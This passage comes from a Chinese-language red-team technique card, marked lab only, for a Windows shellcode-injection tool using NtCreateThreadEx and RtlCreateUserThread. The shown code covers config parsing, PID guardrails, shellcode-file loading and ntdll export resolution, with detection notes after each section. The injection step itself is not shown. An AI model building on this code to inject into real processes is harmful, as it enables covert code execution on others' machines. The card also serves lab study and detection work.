                default: err = "unsupported escape"; return false; // 含 \u，按 E_JSON 拒绝
            }
        }
// 扫描到文本末尾仍未遇到闭合引号，报字符串未终止。
        err = "unterminated string"; return false;
    }
// scalar：解析 JSON 标量值（字符串、数字、true/false/null），结果以原始文本写入 o。
// 输入 s、引用 p、输出 o 与 err；返回 true 表示值合法且 p 指向值后，false 表示缺失值、
// 数字格式错误或遇到嵌套对象/数组等不支持的值类型（调用方按 E_JSON 处理）。
    static bool scalar(const std::string& s, size_t& p, std::string& o, std::string& err) {
// 位置已到末尾说明冒号后缺少值。
        if (p >= s.size()) { err = "missing value"; return false; }
// 字符串值复用 str 解析；数字、布尔与 null 在此按字面解析。
        o.clear(); if (s[p] == '"') return str(s, p, o, err);
// 数字：可选负号、整数部分、可选小数与可选指数，严格按 JSON 数字语法检查。
        if (s[p] == '-' || (s[p] >= '0' && s[p] <= '9')) {
// 记录数字起点；先消费可选负号。
            size_t b = p; if (s[p] == '-') ++p;
// 负号后必须有数字，否则报坏数字。
            if (p >= s.size()) { err = "bad number"; return false; }
// 整数部分：0 后不能再跟数字；1–9 开头则继续消费后续数字；其余非法。
            if (s[p] == '0') ++p; else if (s[p] >= '1' && s[p] <= '9') while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p;
            else { err = "bad number"; return false; }
// 可选小数部分：小数点后至少一位数字，否则报坏小数。
            if (p < s.size() && s[p] == '.') { ++p;
                if (p >= s.size() || s[p] < '0' || s[p] > '9') { err = "bad fraction"; return false; }
                while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p; }
// 可选指数部分：e/E 后可带正负号，且至少一位数字，否则报坏指数。
            if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) { ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
                if (p >= s.size() || s[p] < '0' || s[p] > '9') { err = "bad exponent"; return false; }
                while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p; }
// 数字原始文本（含符号、小数与指数）写入 o，由上层按字段类型再解析。
            o = s.substr(b, p - b); return true;
        }
// 布尔与 null 按字面匹配；匹配时原样写入 o 并推进位置。
        if (s.compare(p, 4, "true") == 0) { p += 4; o = "true"; return true; }
        if (s.compare(p, 5, "false") == 0) { p += 5; o = "false"; return true; }
        if (s.compare(p, 4, "null") == 0) { p += 4; o = "null"; return true; }
// 其他情况（左花括号、左方括号、非法字面量等）属于不支持的嵌套值或语法错误，返回失败。
        err = "unsupported JSON value (flat object required)"; return false;
    }
};
```
条件：见卡头前提；输入为 `--config`/`CSKF_CONFIG`/默认路径读取到的配置文件文本，上限 1 MiB。
检测/噪声：无独立行为，随主流程（配置合并）触发。

### 5. RAII 守卫、配置结构与配置文件读取

本段定义自动关闭句柄的 `HandleGuard`、在异常栈展开时释放远程内存的 `RemoteMemGuard`、保存合并结果的 `Config` 结构、`--help` 文本和读取配置文件的 `loadJsonFile`。`RemoteMemGuard` 默认武装，只有正常释放或确认线程仍在运行（调用 `disarm`）才避免析构时调用 `VirtualFreeEx`；`loadJsonFile` 用 `CreateFileW` 打开 UTF-8 路径，校验大小 ≤1 MiB 后整块读入并交给 `JsonObject::parse`，打开/读取/解析失败返回 1 并在 `err` 写明原因。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 5/11 段：RAII 守卫、配置结构与配置文件读取
// ---------- RAII 守卫：异常栈展开时先释放远程页，再关线程/进程句柄 ----------
// HandleGuard：句柄 RAII 守卫，析构时自动 CloseHandle，避免异常栈展开或提前 return 泄漏句柄。
// 构造时可接管一个 HANDLE（默认 nullptr）；禁止拷贝，防止同一句柄被重复关闭。
// get 返回当前句柄；reset 先关闭旧句柄再接管新句柄。INVALID_HANDLE_VALUE 视为无效句柄，不关闭。
struct HandleGuard {
// 成员与构造函数：默认持有空句柄，也可接管传入的 HANDLE v；构造本身不调用任何系统 API。
    HANDLE h = nullptr; explicit HandleGuard(HANDLE v = nullptr) : h(v) {}
// 析构：仅当句柄非空且不等于 INVALID_HANDLE_VALUE 时关闭；CloseHandle 失败无补救路径。
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
// 禁止拷贝与拷贝赋值，避免两个守卫析构时重复关闭同一句柄。
    HandleGuard(const HandleGuard&) = delete; HandleGuard& operator=(const HandleGuard&) = delete;
// get：返回当前持有的句柄，供 OpenProcess/VirtualFreeEx 等 API 使用。
    HANDLE get() const { return h; }
// reset：若已持有有效句柄先关闭，再接管新句柄 v；用于 openAndGuard 把新打开的进程句柄交给调用方。
// 无返回值；不检查 CloseHandle 结果（句柄即将被替换）。
    void reset(HANDLE v = nullptr) {
        if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); h = v;
    }
};
// RemoteMemGuard：远程内存 RAII 守卫，析构时在目标进程内 VirtualFreeEx(..., MEM_RELEASE) 释放整块分配。
// 构造接收进程句柄、分配基址与大小；armed 表示是否仍拥有释放责任（默认 true）。
// disarm 用于两种场景：正常路径已显式释放，或线程仍运行必须保留远程页；禁止拷贝。
// 注意：MEM_RELEASE 要求 dwSize 为 0 且 lpAddress 为分配返回基址，不能传 regionSize。
struct RemoteMemGuard {
// 成员与构造函数：保存进程句柄、分配基址与区域大小，armed 默认 true；构造不调用系统 API。
    HANDLE proc; PVOID base; SIZE_T size; bool armed = true; RemoteMemGuard(HANDLE p, PVOID b, SIZE_T s) : proc(p), base(b), size(s) {}
// 析构：仅在 armed 且句柄、基址均有效时释放；释放失败无返回值，只能由上层显式路径记录。
    ~RemoteMemGuard() { // MEM_RELEASE 时 dwSize 必须为 0，lpAddress 为分配返回的基址
// 以 MEM_RELEASE 释放整块保留/提交区域，dwSize 固定 0；不修改目标其他内存。
        if (armed && proc && base) VirtualFreeEx(proc, base, 0, MEM_RELEASE);
    }
// 禁止拷贝；disarm 在显式释放成功或决定保留远程页时调用，防止二次释放。
    RemoteMemGuard(const RemoteMemGuard&) = delete; RemoteMemGuard& operator=(const RemoteMemGuard&) = delete;
// disarm：解除释放责任，仅在显式释放成功或确认线程仍运行后调用，防止析构时二次释放或误释放执行中的页。
    void disarm() { armed = false; }
};
// Config：配置合并后的运行时参数集合，初值来自编译期默认宏（D02 第 2 节）。
// 字段：pid（目标 PID）、shellcodeFile（桩路径）、logLevel（日志级别）、configPath（配置入口路径）、
// api（线程创建路径）、mode（内存保护路径）、suspend（是否挂起后恢复）、selftest/help（开关）、waitMs（等待毫秒）。
// 除宏默认外全部可由命令行、环境变量或 JSON 覆盖；最终校验在 resolveConfig 内完成。
struct Config {
// 四个占位符字段的初值取编译期默认宏；shellcodeFile/configPath 以 std::string 保存 UTF-8 路径。
    uint32_t pid = CSKF_TARGET_PID_DEFAULT; std::string shellcodeFile = CSKF_SHELLCODE_FILE_DEFAULT;
    std::string logLevel = CSKF_LOG_LEVEL_DEFAULT; std::string configPath = CSKF_CONFIG_DEFAULT;
// 本卡自有选项的默认值：默认走 NtCreateThreadEx + rw-then-rx，不挂起、不进入自检或帮助。
    std::string api = "ntcreatethreadex", mode = "rw-then-rx"; bool suspend = false, selftest = false, help = false;
// 等待超时默认 5000 ms，合法范围 100–600000 ms，由 --wait-ms 解析时校验。
    uint32_t waitMs = 5000;
};
// printHelp：向 stdout 打印用法说明（选项、取值范围与“仅靶场”提示），供 --help 调用。
// 无输入、无返回值、无失败分支；不读取配置、不访问目标、不写日志，调用后 main 以退出码 0 结束。
void printHelp() {
// 固定用法文本：列出本卡全部命令行选项与枚举取值，不包含任何真实地址、PID 或凭据。
    std::fputs(
        "NtCreateThreadEx / RtlCreateUserThread remote thread (R-C2X-16, lab only)\n"
        "  --pid <uint32>|<SHELLCODE_FILE via --shellcode> / --shellcode <path>\n"
        "  --log-level DEBUG|INFO|WARN|ERROR   --config <path>\n"
        "  --api ntcreatethreadex|rtlcreateuserthread   --mode rw-then-rx|rwx\n"
        "  --suspend   --wait-ms <100..600000>   --selftest   --help\n", stdout);
}
// loadJsonFile：读取并解析 JSON 配置文件。
// 输入 path 为 UTF-8 路径，obj 为解析结果，err 为失败原因；返回 0 表示解析成功，1 表示任何失败。
// 失败分支：路径不能转为 UTF-16、CreateFileW 打开失败、大小 <0 或 >1 MiB、ReadFile 失败、JSON 解析失败。
// 调用方按“是否显式指定配置”和 err 前缀决定最终退出码（E_ARG=1 或 E_JSON=3）。
int loadJsonFile(const std::string& path, JsonObject& obj, std::string& err) {
// 先把 UTF-8 路径转为 UTF-16；转换失败（空串）无法调用宽字符 API，返回失败。
    std::wstring wpath = utf8ToWide(path); if (wpath.empty()) { err = "invalid UTF-8 config path"; return 1; }
// 以只读、共享读方式打开配置；不创建文件，OPEN_EXISTING 保证路径不存在时直接失败。
    HANDLE h = CreateFileW(wpath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
// 打开失败记录 Win32 错误短名；"config open failed" 前缀供上层判断路径不存在或不可读。
    if (h == INVALID_HANDLE_VALUE) { err = std::string("config open failed: ") + winErrName(GetLastError()); return 1; }
// 用 HandleGuard 接管句柄，确保各失败分支 return 时自动关闭。
    HandleGuard hg(h); LARGE_INTEGER sz{};
// 文件大小必须非负且不超过 1 MiB（D02 限制），否则拒绝，防止一次性读入超大文件。
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || (uint64_t)sz.QuadPart > kMaxConfig) {
        err = "config size invalid or > 1 MiB"; return 1;
    }
// 按文件大小分配文本缓冲；空文件也会继续交给 JsonObject::parse 报 "empty JSON"。
    std::string text((size_t)sz.QuadPart, '\0'); DWORD got = 0;
// 非空文件调用 ReadFile 整块读取；失败按配置读取失败返回 1。
    if (!text.empty() && !ReadFile(h, &text[0], (DWORD)text.size(), &got, nullptr)) {
        err = std::string("config read failed: ") + winErrName(GetLastError()); return 1;
    }
// 按实际读取字节数收缩缓冲，再解析 JSON；解析成功返回 0，失败返回 1（err 由解析器填写）。
    text.resize(got); return JsonObject::parse(text, obj, err) ? 0 : 1;
}
```
条件：见卡头前提；默认配置路径不存在时由上层跳过文件层，显式 `--config` 或 `CSKF_CONFIG` 指定时缺失按 `E_ARG` 退出 1。
检测/噪声：读取配置文件本身不修改目标；`CreateFileW` 只读打开配置路径，不产生目标侧进程事件。

### 6. 四层配置合并与参数校验

`resolveConfig` 解析命令行自有选项（`--pid`、`--shellcode`、`--log-level`、`--config`、`--api`、`--mode`、`--wait-ms`、`--suspend`、`--selftest`、`--help`），再按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并取值，并校验路径、日志级别、PID 护栏与配置入口优先级。命令行语法错误与越界返回 1（`E_ARG`），环境变量或 JSON 字段类型解析失败返回 3（`E_VERIFY`），默认配置存在但语法非法返回 3（`E_JSON`）；成功时按最终日志级别重建 `Logger` 并记录一条 `config.loaded`。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 6/11 段：四层配置合并与参数校验
// resolveConfig：解析命令行与配置文件，按 D02 第 3 节四层优先级合并出最终 Config。
// 输入 argc/argv 命令行、cfg 输出配置、log 当前日志器；返回 0 表示配置有效（cfg.help 时由 main 打印帮助），
// 非 0 为退出码：命令行语法/取值错误 1（E_ARG），环境变量或 JSON 字段类型错误 3（E_VERIFY），
// 默认配置存在但内容非法 3（E_JSON），显式配置不可用 1（E_ARG），路径或 PID 护栏失败 1（E_ARG）。
// 合并顺序：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；最终按 log_level 重建 Logger。
int resolveConfig(int argc, char** argv, Config& cfg, Logger& log) {
// 暂存命令行四类占位符选项的原始文本与“是否出现”标志，出现即覆盖低优先级来源（即使值为空串）。
    std::string cliPid, cliShell, cliLevel, cliConfig; bool hasPid = false, hasShell = false, hasLevel = false, hasConfig = false;
// 从 argv[1] 起逐项解析；未知选项、缺值或非法值立即记 fatal 并返回 1。
    for (int i = 1; i < argc; ++i) {
// need lambda：取当前选项的下一个 argv 作为值写入 dst；若缺少下一个参数则记 fatal（E_ARG）并返回 false。
// 捕获 i 与 argc 的引用，成功时递增 i 消费值；调用方在 false 时直接 return 1。
        std::string a = argv[i]; auto need = [&](const char* name, std::string& dst) -> bool {
// 缺值分支：写 fatal（ERROR 级别，rc=1，E_ARG）并返回 false，外层立即结束解析。
            if (i + 1 >= argc) { fatal(log, 1, std::string("missing value for ") + name, "E_ARG"); return false; }
            dst = argv[++i]; return true;
        };
// --help 一旦出现即置标志并提前返回 0，不再解析后续参数或读取配置（帮助优先）。
        if (a == "--help") { cfg.help = true; return 0; }
// 四个占位符选项只记录文本与出现标志，等配置文件与环境变量读完后再按优先级覆盖。
        else if (a == "--pid") { if (!need(a.c_str(), cliPid)) return 1; hasPid = true; }
        else if (a == "--shellcode") { if (!need(a.c_str(), cliShell)) return 1; hasShell = true; }
        else if (a == "--log-level") { if (!need(a.c_str(), cliLevel)) return 1; hasLevel = true; }
        else if (a == "--config") { if (!need(a.c_str(), cliConfig)) return 1; hasConfig = true; }
// --api 只接受 ntcreatethreadex 或 rtlcreateuserthread，其余值记 E_ARG 退出 1。
        else if (a == "--api") {
            if (!need(a.c_str(), cfg.api)) return 1;
            if (cfg.api != "ntcreatethreadex" && cfg.api != "rtlcreateuserthread") return fatal(log, 1, "invalid --api", "E_ARG");
// --mode 只接受 rw-then-rx 或 rwx；rwx 表示分配后不改为 RX。
        } else if (a == "--mode") {
            if (!need(a.c_str(), cfg.mode)) return 1;
            if (cfg.mode != "rw-then-rx" && cfg.mode != "rwx") return fatal(log, 1, "invalid --mode", "E_ARG");
// --wait-ms：解析为 uint32 并要求 100–600000，非法十进制或越界均记 E_ARG 退出 1；
// 上限 600000 ms 防止等待过久，下限 100 ms 避免立即超时。
        } else if (a == "--wait-ms") {
            std::string v; if (!need(a.c_str(), v)) return 1; uint32_t n = 0;
            if (!parseDecimalU32(v, n) || n < 100 || n > 600000) return fatal(log, 1, "invalid --wait-ms", "E_ARG: 100..600000");
            cfg.waitMs = n;
// 无值开关：--suspend 置挂起标志，--selftest 置离线自检标志；两者可与其他选项任意顺序组合。
        } else if (a == "--suspend") cfg.suspend = true; else if (a == "--selftest") cfg.selftest = true;
// 其余参数一律视为未知选项；消息只截取前 64 字符，避免超长 argv 撑大日志。
        else return fatal(log, 1, "unknown argument: " + a.substr(0, 64), "E_ARG");
    }
// 若命令行给了合法 --log-level，先临时提升 Logger 级别，使后续环境变量/JSON 的错误日志也按该级别过滤。
    if (hasLevel && levelFromName(cliLevel) >= 0) log = Logger(levelFromName(cliLevel)); // 命令行级先生效
// 读取四个 CSKF_* 环境变量；空串视为未设置（与 D02 一致）。
// 环境变量按 Windows ANSI 代码页传入，非 ASCII 路径建议改由 JSON 提供。
    std::string envPid, envShell, envLevel, envConfig; if (const char* v = std::getenv("CSKF_TARGET_PID")) if (*v) envPid = v;
    if (const char* v = std::getenv("CSKF_SHELLCODE_FILE")) if (*v) envShell = v;
    if (const char* v = std::getenv("CSKF_LOG_LEVEL")) if (*v) envLevel = v;
// 暂存环境变量文本；envPidNum 稍后解析，失败按 E_VERIFY 退出 3（环境变量类型错误）。
    if (const char* v = std::getenv("CSKF_CONFIG")) if (*v) envConfig = v; uint32_t envPidNum = 0;
// CSKF_TARGET_PID 必须是纯十进制 uint32，否则记 fatal（rc=3，E_VERIFY）。
    if (!envPid.empty() && !parseDecimalU32(envPid, envPidNum)) return fatal(log, 3, "CSKF_TARGET_PID invalid", "E_VERIFY");
// 配置入口优先级：--config > CSKF_CONFIG > 编译期默认宏（cfg.configPath 初值）。
// explicitConfig 表示路径来自命令行或环境变量：显式路径不可用时必须按 E_ARG 退出 1，默认路径不存在则可跳过。
    bool explicitConfig = hasConfig || !envConfig.empty();
// 命令行 --config 覆盖环境变量；两者都未给出时保留宏默认的 ./cskf.json。
    if (hasConfig) cfg.configPath = cliConfig; else if (!envConfig.empty()) cfg.configPath = envConfig;
// 读取配置文件；loadJsonFile 返回非 0 时按“是否显式指定”和失败原因分支处理：
// 默认路径不存在（config open failed）时跳过文件层继续；显式路径任何失败都按 E_ARG 退出 1。
    JsonObject json; std::string jerr; int lr = loadJsonFile(cfg.configPath, json, jerr); // 默认路径不存在时跳过文件层
// 解析失败分支：先区分是否打开失败（路径缺失/不可读），再决定是跳过还是报错。
    if (lr != 0) {
// 只有“打开失败”才视为默认配置不存在可跳过；默认路径存在但内容非法仍按 E_JSON 退出 3。
        bool missing = (jerr.find("config open failed") == 0);
// 显式指定（--config 或 CSKF_CONFIG）的配置不可用：不论缺失还是非法，一律 E_ARG 退出 1。
        if (explicitConfig) return fatal(log, 1, "explicit config unavailable: " + jerr, "E_ARG");
// 默认配置存在但语法/编码/结构非法：记 E_JSON 退出 3。
        if (!missing) return fatal(log, 3, "invalid default config: " + jerr, "E_JSON");
// 解析成功且存在未知字段：只记一次 WARN（级别 2）计数，不输出字段名与值。
    } else if (json.unknownCount > 0)
        log.emit(2, "config.unknown", 0, "ignored unknown JSON fields: " + std::to_string(json.unknownCount));
// 合并阶段（优先级从低到高）：宏默认（cfg 初值）<- JSON 字段 <- CSKF_* 环境变量 <- 命令行。
// JSON 的 target_pid 先按十进制解析，类型不符按 E_VERIFY 退出 3；路径与日志级别先按文本接收，最后统一校验。
// 读取 JSON 的 target_pid；存在时必须能解析为 uint32，否则按字段类型错误退出 3。
    std::string jPid, jShell, jLevel; uint32_t n = 0; if (json.get("target_pid", jPid)) {
        if (!parseDecimalU32(jPid, n)) return fatal(log, 3, "JSON target_pid invalid", "E_VERIFY");
        cfg.pid = n;
    }
// shellcode_file 与 log_level 直接覆盖默认文本，最终路径与枚举校验在下方统一执行。
    if (json.get("shellcode_file", jShell)) cfg.shellcodeFile = jShell; if (json.get("log_level", jLevel)) cfg.logLevel = jLevel;
// 环境变量覆盖 JSON：pid 用已解析的 envPidNum，路径与级别用原始文本。
    if (!envPid.empty()) cfg.pid = envPidNum; if (!envShell.empty()) cfg.shellcodeFile = envShell;
// 环境变量 log_level 覆盖后，命令行 --pid 再覆盖：--pid 在此解析，非法十进制或越界记 E_ARG 退出 1（与 env/JSON 的 3 区分）。
    if (!envLevel.empty()) cfg.logLevel = envLevel; if (hasPid) {
        if (!parseDecimalU32(cliPid, n)) return fatal(log, 1, "--pid invalid", "E_ARG"); cfg.pid = n;
    }
// 命令行 --shellcode 与 --log-level 覆盖低层文本值。
    if (hasShell) cfg.shellcodeFile = cliShell; if (hasLevel) cfg.logLevel = cliLevel;
// 校验最终日志级别：必须是四个大写枚举之一，否则 E_ARG 退出 1；通过后按最终级别重建 Logger。
    int finalLvl = levelFromName(cfg.logLevel);
    if (finalLvl < 0) return fatal(log, 1, "invalid log level", "E_ARG: DEBUG|INFO|WARN|ERROR");
// 重建日志器后，后续校验失败日志才会按最终 <LOG_LEVEL> 过滤。
    log = Logger(finalLvl);
// 最终路径校验：不能为空、必须是合法 UTF-8、UTF-8 字符数 <=260 且能转换为 UTF-16（可被 CreateFileW 使用）；
// 任一不满足记 E_ARG 退出 1。
    if (cfg.shellcodeFile.empty() || !isValidUtf8(cfg.shellcodeFile) ||
        utf8CharCount(cfg.shellcodeFile) > kMaxPathChars || utf8ToWide(cfg.shellcodeFile).empty())
        return fatal(log, 1, "invalid shellcode path", "E_ARG: empty, invalid UTF-8 or >260 chars");
// PID 护栏：拒绝 0、4（System）与当前进程 PID；其余系统关键映像名与 PPL 检查在 OpenProcess 之后执行。
// 拒绝时记 fatal（rc=1，E_ARG），不调用 OpenProcess。
    if (cfg.pid == 0 || cfg.pid == 4 || cfg.pid == GetCurrentProcessId())
        return fatal(log, 1, "target PID rejected by guard", "E_ARG: 0, 4 or current PID");
// 配置有效：以 INFO 级别写一条 config.loaded 摘要（PID、API、模式、等待毫秒、挂起、日志级别、自检标志），
// 不包含配置文件路径、桩文件路径或未知字段；随后返回 0 交给 main 分支处理。
    log.emit(1, "config.loaded", 0, "config loaded: pid=" + std::to_string(cfg.pid) +
             " api=" + cfg.api + " mode=" + cfg.mode + " wait_ms=" + std::to_string(cfg.waitMs) +
             " suspend=" + (cfg.suspend ? "1" : "0") + " log_level=" + cfg.logLevel +
             " selftest=" + (cfg.selftest ? "1" : "0")); return 0;
}
```
条件：见卡头前提；`--pid` 仅接受十进制 uint32，`--wait-ms` 仅接受 100–600000，`--api`/`--mode` 只接受卡头列出的枚举值。
检测/噪声：无目标侧改动；`config.loaded` 在 `INFO` 及以上写出 PID、API、模式、超时、挂起标志、日志级别与自检标志，未知 JSON 字段只记一次计数 `config.unknown`（WARN），不写字段名与值。

### 7. 载荷读取与 ntdll 原生导出解析

`loadPayload` 以 `CreateFileW` 打开 `<SHELLCODE_FILE>`，校验大小在 1 B–16 MiB 之间后循环读取并核对总字节数，文件不存在返回 1（`E_NOT_FOUND`）、被拒返回 4（`E_PERM`）、短读或 I/O 错误返回 2（`E_INTERNAL`）、大小越界返回 3（`E_VERIFY`）；`resolveApis` 从已加载的 `ntdll.dll` 用 `GetProcAddress` 解析分配、写入、查询、保护与线程创建等导出，必需导出缺失记 `api.fail` 并返回 3，`NtTerminateThread` 仅在 `--suspend` 时按非必需解析。`resolveExport` 对每个导出记录 `api.resolved` 与实际地址，供调用链核对。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp 第 7/11 段：载荷读取与 ntdll 原生导出解析
// loadPayload：读取 <SHELLCODE_FILE> 指定的自备测试桩到内存缓冲。
// 输入 cfg.shellcodeFile、日志器与输出 buf；返回 0 成功，否则返回退出码分类：
// 文件不存在 1（E_NOT_FOUND），访问被拒 4（E_PERM），其他打开/读取/短读错误 2（E_INTERNAL），
// 大小不在 1 B–16 MiB 3（E_VERIFY）。失败时 buf 清空或不保证内容，调用方不再继续注入。
int loadPayload(const Config& cfg, const Logger& log, std::vector<uint8_t>& buf) {
// 路径在 resolveConfig 已校验可转 UTF-16；以只读、共享读方式打开桩文件，不创建新文件。
    HANDLE h = CreateFileW(utf8ToWide(cfg.shellcodeFile).c_str(), GENERIC_READ, FILE_SHARE_READ,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
// 打开失败：按 Win32 错误码分类；不存在类错误 rc=1 记 E_NOT_FOUND，其余记 E_INTERNAL。
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError(); int rc = rcFromWinError(e);
// err 前缀按 rc 区分：rc==1 用 E_NOT_FOUND，其余用 E_INTERNAL，并附错误符号名。
        log.emit(3, "payload.load", rc, "open shellcode file failed",
                 std::string(rc == 1 ? "E_NOT_FOUND: " : "E_INTERNAL: ") + winErrName(e)); return rc;
    }
// HandleGuard 保证后续所有返回路径都会关闭桩文件句柄。
    HandleGuard hg(h); LARGE_INTEGER sz{};
// 大小校验：0 字节、负数或超过 16 MiB 均拒绝（零字节写入可能跳过权限检查，不视为有效载荷）。
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || (uint64_t)sz.QuadPart > kMaxPayload) {
        log.emit(3, "payload.load", 3, "shellcode size out of range (1 B - 16 MiB)", "E_VERIFY");
        return 3;
    }
// 按文件大小分配缓冲，准备分块循环读取；want 为期望总字节数。
    size_t want = (size_t)sz.QuadPart; buf.resize(want);
// 循环读取直到读满 want：每次 ReadFile 从 buf[total] 继续写，读取长度不超过剩余字节；
// 读取失败按 ERROR_ACCESS_DENIED 归 4、其他归 2；got==0 表示文件被并发截断，跳出后按短读处理。
    size_t total = 0; while (total < want) {
// 单次 ReadFile 失败：访问被拒归 4（E_PERM），其余归 2（E_INTERNAL），错误符号写入 err。
        DWORD got = 0; if (!ReadFile(h, buf.data() + total, (DWORD)(want - total), &got, nullptr)) {
            DWORD e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            log.emit(3, "payload.load", rc, "read shellcode failed",
                     std::string("E_INTERNAL: ") + winErrName(e)); return rc;
        }
// 读到 0 字节说明文件提前结束（被并发截断），跳出循环由下方 total != want 分支报短读。
        if (got == 0) break; // 文件被并发截断
// 累加本次实际读取字节数。
        total += got;
    }
// 实际读取字节数与文件大小不一致：清空缓冲，记 E_INTERNAL 并返回 2，防止写入不完整桩。
    if (total != want) {
        buf.clear(); log.emit(3, "payload.load", 2, "short read of shellcode file", "E_INTERNAL");
        return 2;
    }
// 读取完整：以 INFO 写 payload.loaded，并在 bytes 字段记录载荷字节数，返回 0。
    log.emit(1, "payload.loaded", 0, "shellcode loaded: " + std::to_string(total) + " bytes", "", (long long)total);
    return 0;
}
// NativeApis：保存从 ntdll.dll 运行时解析出的原生导出函数指针，全部初始为 nullptr。
// 字段按用途分为分配/写入/保护、线程创建（二选一）、恢复/终止线程与保护级别查询；
// resolveApis 负责按模式与 API 选择填充必需项，调用前须确认对应指针非空。
struct NativeApis {
// 分配、写入、保护与查询导出的函数指针；protectVm 仅在 rw-then-rx 模式必需。
    PfnAllocEx allocEx = nullptr; PfnWriteVm writeVm = nullptr; PfnProtectVm protectVm = nullptr;
// 两条线程创建路径各一个指针，按 --api 只解析并使用其中一个。
    PfnCreateThreadEx createThreadEx = nullptr; PfnRtlCreateUserThread rtlCreateUserThread = nullptr;
// 挂起恢复与终止线程；terminateThread 只在 --suspend 时按非必需解析，可能为 nullptr。
    PfnResumeThread resumeThread = nullptr; PfnTerminateThread terminateThread = nullptr;
    PfnQueryInfoProcess queryInfoProcess = nullptr;
}; template <typename T>
// resolveExport：从 ntdll 模块解析单个导出并记录结果。
// 输入 ntdll 模块句柄、导出名 name、输出函数指针 fn、日志器与 required 标志；
// 返回 true 表示解析成功（或非必需导出缺失但可继续），false 表示必需导出缺失。
// 必需导出缺失时写 api.fail（rc=3，E_VERIFY），调用方 resolveApis 据此返回 3；非必需导出缺失只返回 false 不写失败日志。
bool resolveExport(HMODULE ntdll, const char* name, T& fn, const Logger& log, bool required) {
// GetProcAddress 按名称查找导出；返回空表示当前系统无此导出或被裁剪。
    void* p = reinterpret_cast<void*>(GetProcAddress(ntdll, name)); if (!p) {
// 必需导出缺失：写 api.fail（E_VERIFY）说明可能系统版本不支持；非必需导出（NtTerminateThread）静默跳过。
        if (required) log.emit(3, "api.fail", 3, std::string("missing ntdll export: ") + name,
                               "E_VERIFY: unsupported Windows version or export stripped"); return false;
    }
// 写入函数指针并把地址格式化为 0x%p；随后记 api.resolved，供核对实际解析到的地址。
    fn = reinterpret_cast<T>(p); char b[32]; std::snprintf(b, sizeof(b), "0x%p", p);
// 成功解析日志（INFO）；返回 true 让 ok &= 保持成功。
    log.emit(1, "api.resolved", 0, std::string("ntdll export resolved: ") + name + "=" + b); return true;
}
// resolveApis：按当前模式与 API 选择解析本卡需要的 ntdll 导出。
// 输入输出 api（填充函数指针）、cfg（决定必需导出集合）、log；返回 0 全部必需导出就绪，3 表示缺失必需导出。
// 必需集合：NtAllocateVirtualMemoryEx、NtWriteVirtualMemory、NtQueryInformationProcess 恒需；
// rw-then-rx 另需 NtProtectVirtualMemory；按 --api 需 NtCreateThreadEx 或 RtlCreateUserThread；
// --suspend 时另需 NtResumeThread，并尝试解析非必需的 NtTerminateThread。
int resolveApis(NativeApis& api, const Config& cfg, const Logger& log) {
// 取已加载的 ntdll.dll 句柄；不增加引用计数，因此后续不得 FreeLibrary。
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll"); // 不增加引用计数，禁止 FreeLibrary
// 理论上 ntdll 必已加载；拿不到句柄说明环境异常，按 E_VERIFY 退出 3。
    if (!ntdll) return fatal(log, 3, "cannot get ntdll.dll handle", "E_VERIFY"); bool ok = true;
// 三项基础导出恒为必需：分配、写入与保护级别查询（护栏读取 PS_PROTECTION）。
    ok &= resolveExport(ntdll, "NtAllocateVirtualMemoryEx", api.allocEx, log, true);
    ok &= resolveExport(ntdll, "NtWriteVirtualMemory", api.writeVm, log, true);
// NtQueryInformationProcess 同样必需；行尾条件表示仅 rw-then-rx 时才继续解析下一行的保护变更导出，rwx 模式跳过。
    ok &= resolveExport(ntdll, "NtQueryInformationProcess", api.queryInfoProcess, log, true); if (cfg.mode == "rw-then-rx")
// 仅 rw-then-rx 需要 NtProtectVirtualMemory；行尾条件按 --api 决定下一行解析 NtCreateThreadEx 还是走 else 解析 RtlCreateUserThread。
        ok &= resolveExport(ntdll, "NtProtectVirtualMemory", api.protectVm, log, true); if (cfg.api == "ntcreatethreadex")
        ok &= resolveExport(ntdll, "NtCreateThreadEx", api.createThreadEx, log, true); else
// --api rtlcreateuserthread 时解析 RtlCreateUserThread（必需）；行尾条件表示仅 --suspend 时才继续解析下一行的恢复/终止导出。
        ok &= resolveExport(ntdll, "RtlCreateUserThread", api.rtlCreateUserThread, log, true); if (cfg.suspend) {
// --suspend 需要 NtResumeThread（必需）；NtTerminateThread 为非必需导出，缺失时恢复失败无法主动清理挂起线程。
        ok &= resolveExport(ntdll, "NtResumeThread", api.resumeThread, log, true);
        resolveExport(ntdll, "NtTerminateThread", api.terminateThread, log, false);
    }
// 任一必需导出缺失时 ok 为 false，返回 3（E_VERIFY），此时不进入目标操作。
    return ok ? 0 : 3;
}
```
条件：见卡头前提；`<SHELLCODE_FILE>` 必须是自备无害测试桩，路径 UTF-8 且 ≤260 字符；`ntdll.dll` 须为 Windows 10 1809+，`--api`/`--mode`/`--suspend` 决定哪些导出为必需。
检测/噪声：读取桩文件只产生本地文件访问；解析 `ntdll` 导出不触发系统调用，但 `api.resolved` 日志记录各导出地址（本机操作留痕）。

### 8. 目标打开、系统映像/PPL 护栏与架构校验

